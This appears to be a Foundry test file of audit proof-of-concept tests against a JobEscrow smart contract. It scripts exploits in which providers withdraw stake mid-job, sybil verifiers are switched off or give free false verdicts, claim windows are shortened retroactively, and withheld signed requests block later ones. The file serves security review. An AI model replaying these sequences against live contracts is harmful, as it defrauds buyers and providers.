// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// Proof-of-concept tests for the 2026-12-03 external review. Each test PASSES when the weakness is present.
import {AttackTest} from "./Attacks.t.sol";
import {JobEscrow} from "../src/JobEscrow.sol";

contract AuditPoC is AttackTest {
    address v1 = address(0x7E2);

    /// F-1: the dispute deposit is checked only at createJob. The provider unbonds and withdraws its whole
    /// stake during a 30-day job, then commits garbage. The buyer WINS the dispute but the verifier fee is
    /// taken out of the buyer's escrow, and the repeat-offender slash finds nothing.
    function test_poc_deposit_withdrawn_after_job_creation() public {
        _reg(honest, hex"00240801122077", 0xFF, 5e6);
        _age();
        uint256 b0 = usdc.balanceOf(buyer);
        vm.prank(buyer);
        uint256 id = esc.createJob(provider, 50e6, T + 29 days, keccak256("spec"), CAP_CPU);
        assertTrue(esc.disputable(id), "job should start disputable");

        vm.prank(provider);
        reg.requestUnstake(10e6);
        T += 7 days + 1;
        vm.warp(T);
        vm.prank(provider);
        reg.withdrawStake();
        assertEq(reg.stakeOf(provider), 0, "stake gone");

        vm.prank(provider);
        esc.commitResult(id, keccak256("garbage"));
        vm.prank(buyer);
        esc.challenge(id);
        address v = _assign(id);
        assertTrue(v == honest, "honest verifier drawn");
        vm.prank(honest);
        esc.submitVerdict(id, false, bytes32(uint256(1)));

        uint256 b1 = usdc.balanceOf(buyer);
        // buyer won, yet is short the verifier fee (2.5 USDC on a 50 USDC job)
        assertEq(b0 - b1, 2_500_000, "buyer pays the verifier fee despite winning");
    }

    /// F-2: verifier availability is only checked when the buyer challenges. A provider that controls the
    /// only verifiers for a capability can switch them off after committing, making its jobs unchallengeable.
    function test_poc_provider_turns_off_verifiers_then_collects() public {
        _reg(v1, hex"00240801122088", uint256(1) << CAP_CPU, 5e6); // provider's own sybil verifier
        _age();
        assertTrue(esc.verifierAvailable(CAP_CPU, buyer, provider), "buyer sees a verifier at hire time");
        uint256 id = _job(5e6, CAP_CPU);
        vm.prank(provider);
        esc.commitResult(id, keccak256("garbage"));
        vm.prank(v1);
        reg.deactivate();
        vm.prank(buyer);
        vm.expectRevert(bytes("no verifier available"));
        esc.challenge(id);
        T += 1 hours + 1;
        vm.warp(T);
        uint256 p0 = usdc.balanceOf(provider);
        esc.finalize(id);
        assertTrue(usdc.balanceOf(provider) > p0, "provider paid for garbage");
    }

    /// F-3: a verifier is never slashed for a false verdict. A buyer-controlled verifier rules against an
    /// honest provider: buyer gets everything back, the sybil earns the fee out of the provider's stake,
    /// and the sybil's own deposit is untouched.
    function test_poc_false_verdict_is_free() public {
        _reg(sybil, hex"00240801122099", uint256(1) << CAP_CPU, 5e6);
        _age();
        uint256 b0 = usdc.balanceOf(buyer);
        uint256 st0 = reg.stakeOf(provider);
        uint256 id = _job(20e6, CAP_CPU);
        _commit(id); // honest result
        vm.prank(buyer);
        esc.challenge(id);
        assertTrue(_assign(id) == sybil, "sybil is the only eligible verifier");
        vm.prank(sybil);
        esc.submitVerdict(id, false, bytes32(0));
        assertEq(usdc.balanceOf(buyer), b0, "buyer got the job for free");
        assertEq(st0 - reg.stakeOf(provider), 1e6, "honest provider slashed the verifier fee");
        assertEq(usdc.balanceOf(sybil), 1e6, "sybil paid");
        assertEq(reg.stakeOf(sybil), 5e6, "sybil deposit untouched");
    }

    /// F-5: a session's claimWindow is read at claim time; the owner shortening it lets the buyer reclaim
    /// a hold the provider had already earned.
    function test_poc_claim_window_retroactive() public {
        vm.prank(buyer);
        uint256 sid = esc.openSession(provider, 10e6, 3600, bytes32(0));
        T += 3600 + 2 hours;
        vm.warp(T); // provider still inside its 1-day claim window
        vm.prank(owner);
        esc.setWindows(1 hours, 1 hours, 1 hours, 1 hours);
        uint256 b0 = usdc.balanceOf(buyer);
        esc.closeExpired(sid);
        assertEq(usdc.balanceOf(buyer) - b0, 10e6, "whole hold refunded; provider's claim lost");
    }

    /// F-6: one nonce counter for all signed buyer requests and no way to cancel: a relayer that withholds
    /// request N blocks every later gasless request of that buyer until N is used or expires.
    function test_poc_withheld_signed_request_blocks_later_ones() public {
        bytes32 th = esc.JOB_REQUEST_TYPEHASH();
        uint256 exp = T + 1 days;
        bytes memory sig1 = _sig(buyerKey, _escDigest(keccak256(abi.encode(th, buyer, provider, uint256(1e6), T + 600, keccak256("b"), CAP_CPU, uint256(1), exp))));
        vm.expectRevert(bytes("bad buyer signature"));
        esc.createJobWithSig(buyer, provider, 1e6, T + 600, keccak256("b"), CAP_CPU, exp, sig1, 0, 0, 0, bytes32(0), bytes32(0));
    }
}
